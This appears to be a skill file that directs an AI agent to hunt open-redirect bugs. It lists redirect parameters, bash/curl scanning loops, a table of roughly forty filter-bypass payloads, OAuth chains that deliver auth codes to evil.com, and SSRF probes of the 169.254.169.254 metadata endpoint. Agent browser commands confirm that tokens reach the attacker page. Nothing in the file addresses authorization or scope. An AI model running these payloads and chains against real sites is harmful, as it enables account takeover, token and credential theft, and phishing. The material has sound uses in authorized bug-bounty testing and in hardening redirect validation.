---
name: hunt-open-redirect
description: Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, meta refresh, header injection. Use when hunting redirect bugs or building ATO chains.
sources: hackerone_public, github
---

## Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri on a trusted domain is itself an open redirect → auth code + state sent to attacker → ATO
- **Open redirect → OAuth `state`/`nonce`/error-path redirect** — the OAuth error path (`invalid_scope`/`access_denied`) or a `state`/`post_logout_redirect_uri` param bounces the browser to attacker URL with token material in the fragment (#26962, #55525, #972601, #1245165, #846389, #1369806)
- **Open redirect → SAML/SSO interstitial bypass** — `//` or path-doubling redirects past the "leaving site" interstitial so no warning is shown (#178345)
- **Open redirect → phishing with brand-lookalike host** — attacker registers the TLD the whitelist appends (`.np`, `.mx`), so the full hostname looks brand-owned (#103772, #55546)
- **Open redirect → SSRF escalation** — if the redirect is followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session
- **Open redirect → token/transfer ATO** — victim signed into the attacker's account confirms a transfer/account-link on the attacker's page (#905607, #3723458)

---

## Attack Surface Signals

**Redirect params — first-pass grep:**
```
?redirect=
?next=
?url=
?return=
?returnTo=
?return_url=
?return_to=
?returnurl=
?retURL=
?continue=
?continue[to]=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?redirect_url=
?redirect_to=
?redirection_url=
?result_url=
?callback=
?checkout_url=
?success_url=
?cancel_url=
?r=
?u=
?to=
?jump=
?out=
?link=
?logout=
?goto=
?exit=
?open=
?window=
?click=
?referrer=
?wp_http_referer=
?next_url=
/logout?returnTo=
/logout?next=
/login?next=
/sso?callback=
```

**Non-obvious sinks — fingerprint then probe:**
- OAuth/OIDC: `?state=`, `?nonce=`, `?prompt=`, `?acr_values=`, `?authorize_callback=`, `?post_logout_redirect_uri=`, and the **error paths** (`error=access_denied`, `error=invalid_scope`) that bounce back to `redirect_uri` without validation (#1245165, #846389, #26962, #55525, #972601)
- SAML SSO `sign_in` endpoints — parse the SAMLRequest, probe `//` and path-doubling (`/sso/sign_in//evil.com`) (#171398, #178345)
- Host header on any 301/302 generator: `Host`, `X-Forwarded-Host`, `X-Forwarded-Proto` (#7357, #1444675, #1479889, #369447, #210875, #2828499)
- Theme/preview builders: `?domain_name=` (#101962)
- CDN asset wrappers: `?asset=`, `?get-cdn-asset=` (#905737)
- PDF/document viewers: `?file=` (#131082)
- Shorteners and link-wrappers: `?fallback=`, `?u=`, `/link?url=` (#967284, #1634105, #6035)
- Interstitial link-wrappers (`jump.php`/`out.php`/`go.php`) — if the app wraps external links as an anti-redirect measure, audit EVERY content type/route that emits links; inconsistent wrapper coverage (illusts wrapped, novels not) is the bypass (#541862)
- CMS login/error pages: `?failed=`, `?referrer=` POST form fields (#1257753, #172746)
- POST body form fields (not GET params) — dropdown values used verbatim as the redirect host: `install_app[Select a store]` (#405697)
- Firebase Dynamic Links / branded shorteners — regex misconfiguration lets `?link=` redirect anywhere (#1066410)
- Account disconnect/unlink: `?next=` on `disconnect` (#224317, #238117)
- Multipart `*_url` fields (`resume_url`, `cover_letter_url`) — **stored redirect** triggered by another user (#203726)
- Form-action sinks: `?recipient=` — the whole POST body incl. `authenticity_token` goes to the attacker URL (#49759, #50752)
- Signed/encoded redirect params: `?prejoin_data=`, `?weg_digest=`, base64-`?url=` (#400982, #22142, #373916, #373932, #1977222)
- Legacy Flash `.swf` (clickTag/link) endpoints (#6564, #209520)
- Mobile: exported/browsable Android activities `intent://…#Intent;S.URL=` (#2555949), QR-scan auto-open (#1946534)
- Framework debug/proxy routes: `/rails/actions` (#904059), `/public/redirect` (#3286945), `redir.html` (#1634105)

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Redirect Parameters
```bash
# Extract all redirect candidates from crawl
cat $RECON_BASE/$TARGET/urls.txt | gf redirect > $RECON_BASE/$TARGET/redirect-candidates.txt
wc -l $RECON_BASE/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout|state|nonce|redirect_url|return_url|retURL|result_url|callback|fallback|asset|domain_name|endpoint|prejoin_data|referrer)" \
  $RECON_BASE/$TARGET/urls.txt >> $RECON_BASE/$TARGET/redirect-candidates.txt

# OAuth / logout / SSO redirect surfaces
grep -iE "(oauth|authorize|sso|saml|sign_in|logout|disconnect|unlink)" \
  $RECON_BASE/$TARGET/urls.txt >> $RECON_BASE/$TARGET/redirect-candidates.txt

# Hidden redirect discovery via login trick:
# 1. Register and log in as a user
# 2. Copy the profile page URL (e.g. /accounts/profile)
# 3. Logout, clear cookies, go to homepage
# 4. Paste the profile URL in the address bar
# 5. After being redirected to login, check for redirect params (next, retUrl, etc.)
# 6. Test those params with an external domain
```

### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat $RECON_BASE/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### Phase 4 — OAuth Chain Test
```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" $RECON_BASE/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

### Phase 6 — OAuth, host-header, and encoded-target sweep

```bash
# OAuth state/nonce/prompt/acr_values — checked for equality, never for origin
grep -iE "state|nonce|acr_values|post_logout_redirect_uri" $RECON_BASE/$TARGET/urls.txt

# OAuth error path: request an invalid scope so the server bounces to redirect_uri in an error flow
curl -s -I "https://$TARGET/oauth/authorize?response_type=code&redirect_uri=https://evil.com&scope=bogus"

# Host header redirects — replay every 301/302 with a hostile Host / X-Forwarded-Host
curl -s -I "https://$TARGET/short/abc123" -H "Host: evil.com"
curl -s -I "https://$TARGET" -H "X-Forwarded-Host: evil.com"

# Base64 / hex / double-encoded targets when plain url= is blocked
echo -n "https://evil.com" | base64   # then url=<b64>
```

---

## Payload & Detection Patterns

Every row below is a live dialect from the H1 corpus. Send the param value as-is; the server's `Location:` header is the oracle. If a plain value returns 200 but an encoded dialect returns 302, the validator is specific — encoding is the bypass.

| Dialect | Payload | Reports |
|---------|---------|---------|
| Basic absolute | `https://evil.com` | #6035 |
| Protocol-relative | `//evil.com` | #223326 |
| Bare scheme, no slash | `https:evil.com` | #260744 |
| Single slash | `http:/www.evil.com` | #6357 |
| Case-mixed scheme | `Http:evil.com` | #411723 |
| Triple slash | `///evil.com` | #223326, #76738, #905607, #794144 |
| 4+ slashes | `////evil.com` | #794144, #537047, #440484 |
| Encoded slashes + query | `%2f%2f%2fevil.com%3f` | #504751 |
| Backslash | `/\\evil.com` or `/\evil.com` | #1782514, #3581815 |
| Encoded backslash-@ | `https:evil.com\@target.com` (`%5C%40`) | #2812583 |
| Mixed slash | `\/\/evil.com/` or `/\/evil.com/` | — |
| At-sign | `https://target.com@evil.com` | #330008 |
| Bare at-sign prefix | `@evil.com/` | #155222, #39631, #842035 |
| Encoded at-sign | `https://target.com%40evil.com` | — |
| At-sign + traversal | `https://evil.com@target.com/../` | #625546 |
| At-sign + backslash | `\@evil.com` | #840736 |
| `..;` semicolon segment | `//evil.com/..;/css` | #1530396, #387007 |
| `..//` traversal | `/..//evil.com` | #169759, #3599248 |
| Encoded traversal | `%2f%2e%2e`, `%2e%2e`, `%2F.` | #45516, #1354255, #39198, #99435 |
| Host via path concat | `https://target.com/index.php.evil.com` | #320376, #439075, #562417 |
| TLD appendage (leading dot) | `checkout_url=.np` → `shop.myshopify.com.np` | #103772 |
| TLD suffix takeover | `return_to=.mx%2F` → `ecommerce.shopify.com.mx` | #55546 |
| Whitelisted-now-expired domain | `r=https://dragynslair.live/...` | #1327742 |
| Tag-strip prefix | `<>//evil.com` | #196846 |
| Control char / null | `%01` after `https:` | #260744 |
| CRLF | `evil.com%0d%0aLocation: https://evil.com` | — |
| `;@` combined | `///;@evil.com` | #211213 |
| Query brand decoy | `//evil.com/?www.target.com/...` | #1213580 |
| Query demote | `//evil.com/?target.com/...` (`/?=`) | #400982 |
| Fragment whitelist trick | `//evil.com/#.target.com` | #798742 |
| Unicode fullwidth dot | `evil%E3%80%82com` | — |
| Double-encoded unicode | `%25E3%2580%2582` + trailing `%3F` | #1032610 |
| Degree symbol | `?redir=target.com/°evil.com` | — |
| Split unicode norm | `https://evil.c℀.example.com` | — |
| Whitespace | `evil.com%09` / `%20` | — |
| Parameter pollution | `?next=target.com&next=evil.com` | — |
| Base64 target | `url=` + base64(`https://evil.com`) | #22142, #373916, #373932, #99435 |
| JS scheme in redirect | `javascript:window.location=...` | #50379, #683298 |
| Data URI | `data:text/html,<script>location='https://evil.com'</script>` | — |
| Homoglyph | `http://ⓔⓥⓘⓛ.ⓒⓞⓜ` | — |
| Integer IP | `http://2130706433/` | #50752 |
| Folder-as-domain | `/folder/www.evil.com` | #469803 |

**Detection commands:**
```bash
# Header + body oracle: many filters fix the Location header but leave the in-page href open
curl -s -I --max-redirs 0 "https://$TARGET/redir?url=//evil.com" | grep -i location
curl -s --max-redirs 0 "https://$TARGET/redir?url=//evil.com" | grep -oiE 'href="[^"]+"|[0-9]+;url=[^"]+'

# Automation sweep (gf + qsreplace + openredirex)
cat $RECON_BASE/$TARGET/urls.txt | gf redirect | qsreplace "//evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
pip3 install openredirex && openredirex -l $RECON_BASE/$TARGET/redirect-candidates.txt -p evil.com

# Base64 variants to probe when plain is blocked
python3 -c "import sys;print(__import__('base64').b64encode(sys.argv[1].encode()).decode())" "https://evil.com"
```

---

## Common Root Causes

1. **Substring / `stristr` contains-check on the whitelist** — `evil.com?target.com` or `target.com.evil.com` passes because the trusted string is merely *present*, not anchored (#44157, #236599, #798742, #625546, #840736)
2. **Prefix / starts-with validation that trusts a marker it reflects back** — `https://target.com.evil.com` passes `startsWith('https://target.com')` because the marker is attacker-influenced (#330008, #155222, #842035)
3. **Whitelist includes a domain the attacker can register** — registrable TLD appendage (`.np`, `.mx`), expired/registrable partner domains, or free subdomain hosts trusted for redirects (#103772, #55546, #1327742, #104087)
4. **Whitelist trusts a host but the redirect path is attacker-controlled** — trusted host + attacker-`../`-controllable path = attacker chooses the final hop (#159522, #165046, #1050193)
5. **Denylist that misses normalization orders** — `//`, `///`, `////`, `/..//`, `..;`, backslash, case-mixed scheme, single-slash (#223326, #537047, #3599248, #387007, #6357, #411723)
6. **Validator regex with unescaped metacharacters** — unescaped `.` matches any char, `*` spans separators; sourcemap disclosure exposes the validator for guided bypass (#3723458)
7. **Framework redirect sanitation bypass** — Rails `redirect_to params.merge(...)` honors an attacker-supplied `host` key; Rails 7 `redirect_to` re-normalizes `//` to a valid external URL (#214034, #1865991)
8. **OAuth/OIDC error path skips redirect_uri validation** — `invalid_scope`/`access_denied` bounces to an unvalidated `redirect_uri`; `state` is checked for equality, never for origin (#26962, #55525, #972601, #1245165, #846389)
9. **Host header trusted for URL generation** — 301s and shortener URLs built from `Host`/`X-Forwarded-Host`/`X-Forwarded-Proto` (#7357, #1444675, #1479889, #369447, #210875, #2828499)
10. **SAML SSO domain config accepts extra dots** — `hackerone..com` passes a loose domain match and controls the callback (#171398)
11. **Server parser vs browser parser differential** — server normalizes `%2e%2e`, Firefox/IE/Edge don't; server validates one URL, the browser follows another; or the browser shortcuts the redirector entirely (#1354255, #99435, #1579374)
12. **Location-header-only filtering** — the header is sanitized but the in-page `<a href>`/meta-refresh fallback still points at the attacker URL (#260744)
13. **Encrypted/signed redirect param forgeable** — CBC cut-and-paste plus an encryption oracle on the same key (#126203)
14. **Client-side redirect sinks** — `window.location` from a reflected/JSONP value, iframe without sandbox → top navigation, stored XSS that later issues `window.open` (#143240, #437142, #819362, #1977222)
15. **Framework debug/proxy routes** — `/rails/actions` and app redirect wrappers with no target validation (#904059, #3286945)
16. **Form-action sink** — a `recipient`-style param controls where the whole POST body (incl. `authenticity_token`) is submitted (#49759, #50752)
17. **Interstitial wrapper applied inconsistently** — the anti-redirect wrapper (`jump.php`/`out.php`/`go.php`) sanitizes some content types but not others; custom link markup (`[[jumpuri:visible > real]]`) can display a trusted URL while redirecting to the attacker (#541862)

---

## Bypass Techniques

1. **N-slash padding** — `//` blocked? try `///`, `////`, `/////`; each prefix is handled by a different normalization layer (#223326, #537047, #794144)
2. **Re-order normalization** — fixes reject `//evil.com` but accept `/..//evil.com` or `//evil.com/..;/` because traversal resolution happens before authority extraction (#3599248, #387007, #1530396)
3. **Bare-scheme / single-slash protocols** — `https:evil.com`, `http:/www.evil.com`, `Http:evil.com` bypass parsers that require `//` (#260744, #6357, #411723)
4. **Backslash for the second slash** — `/\\evil.com`, `/\evil.com`, `%5C%40` — browsers accept `\` as `/` (#1782514, #3581815, #2812583)
5. **At-sign prefixes** — `@evil.com/` alone (no scheme) can pass protocol checks; pair with a path-traversal fragment (`@target.com/../`) to confuse parser state; a missing trailing slash can turn `hostname/path` into `userinfo@host` (`/@google.com` → `http://target.org@google.com`) (#155222, #39631, #842035, #625546, #840736, #309058)
6. **Encoded traversal into host resolution** — `%2e%2e`, `%2f%2e%2e`, `%2F.` exploit clients that decode before normalization; some are browser-specific (Firefox-only) (#1354255, #45516, #99435)
7. **Leading-dot TLD appendage** — if the app concatenates a suffix onto your input (`domain` + `input`), a leading `.` extends the TLD (`.np`, `.mx%2F`); then *register* the appended zone to fully control the site (#103772, #55546)
8. **Registrable / expired whitelisted domains** — a whitelist entry whose domain you can buy or that already points at attacker infra is a standing bypass (#1327742)
9. **Whitelist-position tricks** — trusted domain in query, fragment, or as a reflected marker: `//evil.com/?www.target.com/`, `//evil.com/#.target.com` (#1213580, #798742)
10. **OAuth error-path and state** — force `error=invalid_scope`/`access_denied` and watch the bounce; fuzz `state`, `nonce`, `prompt`, `acr_values`, `post_logout_redirect_uri` (#26962, #972601, #1245165, #1369806)
11. **Host-header redirects** — replay 301/302 surfaces with hostile `Host`, `X-Forwarded-Host`, `X-Forwarded-Proto` (#7357, #1444675, #210875)
12. **SAML `//` path-doubling** — `sign_in//evil.com` bypasses the interstitial while still passing SAML validation (#178345)
13. **Tag-strip prefix** — `<>//evil.com` — an HTML-stripping layer eats `<>` and re-emits the raw URL (#196846)
14. **Control characters** — `%01` after `https:` keeps the scheme but kills a strict match; a trailing `%3F` demotes hostile text into the query (#260744, #1032610)
15. **Double encoding** — when one decode pass runs, `%25` decodes to `%`, then the browser re-encodes: `%25E3%2580%2582` (#1032610)
16. **Client-side only** — iframe `window.open`/`window.top` without sandbox, meta-refresh with a `%00` tag-name split, SVG upload whose `onload` fires on the trusted host, JSONP reflecting `redirect_uri` into JS (#437142, #978680, #368927, #104087, #143240)
17. **Browser-behavior shortcuts** — some browsers (Brave) skip a known redirector and navigate to the destination directly, defeating the server-side check; a link-trust/URL-preview UI can also host a trusted-looking open redirector (l.facebook.com/l.php, google.com/url) as the actual hop (#1579374, #296706)
18. **Signed/encrypted redirect params** — flip a bit / cut-and-paste a ciphertext block when integrity isn't protected; if an endpoint decodes your block and echoes the URL, use it as an oracle (#126203)
19. **Inconsistent wrapper coverage** — when external links are wrapped through an interstitial, enumerate every route/content type that emits links and check the wrapper is always applied; a content type that bypasses the wrapper is a fresh open redirect, and markup that controls display-text vs real href doubles as UI spoofing (#541862)

---

## Gate 0 Validation

Apply to every candidate before writing it up:

1. **Is the redirect actually open?** — the `Location:` header or browser navigation must land on a domain you fully control, not a sanitized echo. Confirm in a real browser, not just curl.
2. **Does an attacker control the trigger?** — is the parameter user-supplied, or does the redirect require the victim to already be logged in or pass a CSRF-free interaction? A pure self-redirect with no attacker-controlled parameter is not an open redirect.
3. **What is the real impact?** — standalone redirects are Low. Map the chain (OAuth token theft, ATO, session fixation, SSRF) and prove the token/code actually reaches attacker control before reporting.

---

## Real Impact Examples

- **OAuth `state` leak to attacker domain (ATO chain)** — a social-login `state` param redirects to an attacker URL; the victim's browser ships the full callback (incl. token material) to the attacker page (#1245165, #846389)
- **SAML interstitial bypass** — the SSO flow redirects `//` past the "leave site" interstitial; users get no warning before landing on the phishing page (#178345)
- **Host header shortener hijack** — a link shortener built the destination from `Host`; a hostile Host makes the shortened URL 302 to the attacker for every visitor (#210875, #1479889)
- **Brand-lookalike full-domain phishing** — `checkout_url=.np` made the redirect land on `shop.myshopify.com.np`, a zone the attacker registers; the URL looks brand-owned to victims (#103772, #55546)
- **Token theft via expired whitelisted domain** — the redirect target was on a whitelisted-but-registrable domain; the attacker re-registered it and collected OAuth access tokens (#1327742)
- **Account takeover via redirect-page confirmation** — attacker signed into the victim's account, redirected the victim to an attacker-controlled page, and the victim's confirmation authorized the takeover (#905607, #3723458)
- **Credential theft via form-action sink** — a `recipient` param controls where the login POST (with CSRF token) is submitted; the victim enters credentials and the attacker page receives them (#49759, #50752)

---

## Disclosed Report Citations

All techniques above are grounded in disclosed H1 reports. IDs only — pull each body from the OPENREDIRECT corpus for the full trace.

**Classic param sinks**
#12949, #2414, #6035, #1081406, #140447, #1634105, #172746, #203726, #22142, #277502, #380939, #469803, #905737, #967284, #1050193, #1257753, #131082

**OAuth / OIDC**
#26962, #7900, #143240, #1245165, #846389, #1369806, #226408, #25160, #283460, #3099816, #972601, #55525

**SAML / SSO**
#171398, #178345

**Host-header redirects**
#7357, #1444675, #1479889, #210875, #2828499, #369447, #1397804

**Bare / encoded / traversal dialects**
#6357, #260744, #411723, #50752, #1032610, #123625, #1530396, #158434, #165046, #169759, #196846, #211213, #223326, #223718, #320376, #3599248, #387007, #39198, #400982, #413426, #439075, #45516, #49759, #50379, #504751, #537047, #55546, #625546, #683298, #76738, #794144, #798742, #840736, #842035, #905607, #99435, #103772, #1213580, #1327742, #1354255, #155222, #1782514, #178278, #309058, #3581815, #2812583, #330008, #3723458

**Server-side / framework**
#904059, #1865991, #214034, #215970, #3286945, #126203

**Client-side / mobile / misc**
#104087, #1066410, #1166766, #129091, #1579374, #1946534, #1977222, #209520, #236599, #246897, #2555949, #296706, #368927, #405697, #437142, #499348, #541862, #6564, #765227, #819362, #978680, #111968, #1788006, #52035, #159522, #224317, #238117

---

## Validation Subagent

Deploy a validation subagent to re-check every finding before the 2nd-pass verify. Use the browser to validate in a real Chromium context — curl/Burp cannot simulate client-side sinks (meta-refresh, `window.location`, form-action submission):

```bash
# Verify browser follows redirect to attacker URL
openswarm-browser "Navigate to https://target.com/redirect?url=https://evil.com and confirm the browser lands on evil.com"

# Check if redirect works in OAuth flow context
openswarm-browser "Start OAuth flow at https://target.com/oauth/authorize?redirect_uri=https://target.com/redirect?url=https://evil.com and verify the auth code is sent to evil.com"

# Direct extraction (no API key needed)
openswarm-browser extract <url> "<js_expression>"
```

Use direct `navigate`/`extract` commands when no AI agent is needed. Use the AI Agent (requires API key) for autonomous multi-step validation.

Protocol for the validation subagent:
1. Replay the exact trigger (param, header, or stored value) from the skill.
2. Confirm the browser (not just `Location:`) lands on attacker-controlled content — read the page's final origin.
3. For OAuth/ATO chains, prove the token or auth code reaches the attacker page, not just a redirect landing.
4. Test each dialect twice: once against the header, once against the in-page fallback (`<a href>`, meta-refresh) — header sanitization often leaves the body open.

---

## Related Skills & Chains

| Open redirect finding | Chain to | Skill |
|----------------------|----------|-------|
| Any open redirect | OAuth redirect_uri / state bypass | hunt-oauth, hunt-ato |
| SAML interstitial bypass | SSO phishing | hunt-saml |
| Host-header redirect | shortener / URL hijack, cache poisoning | hunt-host-header, hunt-cache-poison |
| Server-side redirect | SSRF via followed redirect | hunt-ssrf |
| JS scheme / form-action sink | XSS, credential theft | hunt-xss, hunt-csrf |
| Logout redirect | session fixation | hunt-session |
| Base64 / signed param | forgeable redirect | hunt-jwt-confusion (signed params) |
